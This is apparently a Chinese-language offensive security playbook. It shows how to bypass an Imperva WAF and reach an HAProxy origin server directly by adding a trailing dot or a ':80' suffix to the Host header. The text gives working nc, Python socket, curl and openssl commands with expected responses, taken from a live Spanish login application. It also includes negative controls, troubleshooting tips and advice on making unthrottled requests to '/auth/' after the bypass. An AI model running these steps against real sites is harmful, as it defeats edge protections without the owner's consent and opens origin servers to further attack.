# HAProxy Host 精确匹配缺陷 → Host 尾点 / :80 后缀直达源站（绕 Imperva）

## 适用面
源站为 HAProxy，且其 Host 规则（ACL/后端选择）对 Host 做**字面精确匹配**：
精确 Host 匹配不到任何后端 → 静默丢弃；带尾点或端口后缀的 Host 匹配到"直连 App 后端"。
结果：不经边缘 WAF 的直连信道被打开，响应中不再出现边缘特征。

## 前置条件
1. 已获得目标子域的真实源站 IP（例：`<ORIGIN_IP>`），且该 IP 的 80/443 对本机 TCP 可达；
2. 该子域正常访问时前置 Imperva/Incapsula（响应带 `X-Cdn: Imperva` 或 `visid_incap_*`）；
3. 无需任何凭据 / Cookie / 解 reCAPTCHA；
4. 本机若挂 HTTP 代理/代理池，全程 `--noproxy '*'` 或显式直连 IP，否则会被代理按 Host 二次分流造出假阳性。

## 0) 基线：确认是接入层丢弃，而非服务不存在
```
printf 'GET / HTTP/1.1\r\nHost: <vhost>\r\nConnection: close\r\n\r\n' \
  | timeout 10 nc <ORIGIN_IP> 80 | xxd | head
```
期望：连接建立后 **0 字节**，6–8s 超时（静默丢弃）。
若返回 403/404/挑战页，则未进到这一层，换端口或确认 IP。

## 1) 主判据：Host 尾部加一个点
```python
import socket
ip, host = "<ORIGIN_IP>", "<vhost>."
s = socket.create_connection((ip, 80), 10)
s.sendall(f"GET / HTTP/1.1\r\nHost: {host}\r\nConnection: close\r\n\r\n".encode())
buf = b""
while True:
    d = s.recv(65535)
    if not d:
        break
    buf += d
print(buf.decode("latin1"))
```
期望回显（实测形态）：
```
HTTP/1.1 200 OK
Content-Length: 6121
Set-Cookie: PHPSESSID=<REDACTED>; path=/

<title>Autorización externa - AutorizaIP</title>
```
**判定成立的三条同时满足**：
- 状态 200 且正文是该应用自己的登录页（非边缘拦截页）；
- 响应头**没有** `X-Cdn: Imperva`；
- 响应中**没有** `visid_incap_*` cookie。

## 2) 等价形态：Host + 端口后缀
```
Host: <vhost>:80
```
同样返回 200 / 6121B。证明是 Host **精确匹配缺陷**，不是单点拼写巧合。

## 3) HTTPS 版（SNI 必须为真实域名）
```bash
curl -sk --noproxy '*' --resolve <vhost>:443:<ORIGIN_IP> \
     -H 'Host: <vhost>.' -D - -o page.html 'https://<vhost>/'
# 或
openssl s_client -connect <ORIGIN_IP>:443 -servername <vhost> -quiet
```
期望：TLS 握手成功，证书 CN=`*.<父域>`，HTTP/1.1 200 / 6121B。
Host 尾点与 SNI 分离是这个技巧的关键：SNI 用于选中证书/默认后端，Host 用于绕过 ACL。

## 4) 阴性对照（必做，排除泛解析 / 默认后端）
| Host | 期望 |
|---|---|
| `random991.<父域>` | 301 → `https://random991.<父域>/` |
| `random991.<父域>.` | 503 |
| `totally-random.example` | 503 |

三条均符合，才说明尾点形态命中的是 **该 vhost 专属的直连后端 ACL**，而不是 HAProxy 默认后端。

## 5) 打通信道后的能力边界
- 可对 `/auth/` 等接口做不受 Imperva 限速/机器人规则约束的常速请求；
- 该登录表单本身带 CSRF 令牌 + 最小填充时间检查 + reCAPTCHA，实测若干 POST 变体响应同构（`alert('Error en la identificación')`），**未取得认证绕过**；
- 因此本条影响面 = 边缘防护绕过 + 源站暴露 + 后续攻击面重新评估，而非直接认证绕过。

## 6) 失败排查
| 现象 | 原因 / 处理 |
|---|---|
| 尾点也被静默丢弃或 503 | 该 vhost 不在直连 ACL；换其它同级子域，或只用 `:80` 后缀形态 |
| 尾点返回 301/302 到 https | 命中 HTTP→HTTPS 跳转规则；改打 443 |
| 仍看到 `X-Cdn: Imperva` | 请求压根没到源站：透明代理接管/DNS fake-ip；用 `--noproxy '*'`、显式 IP、原始 socket |
| 200 但 body 是代理错误页 | 同上，代理造出的假阳性；核对 `Content-Length` 与页面标题 |
| 客户端"规范化"掉尾点 | 用原始 socket，别依赖高层 HTTP 库的 Host 处理 |

## 落地经验
- 这类缺陷的**信噪比极高**：一次三变体对照（精确 / 尾点 / 端口后缀）加三条阴性对照即可定论，不需要爆破。
- 一旦打通，之前"被 WAF 按出口 IP 整段拦"的负面结论全部作废，必须换到直连信道重测。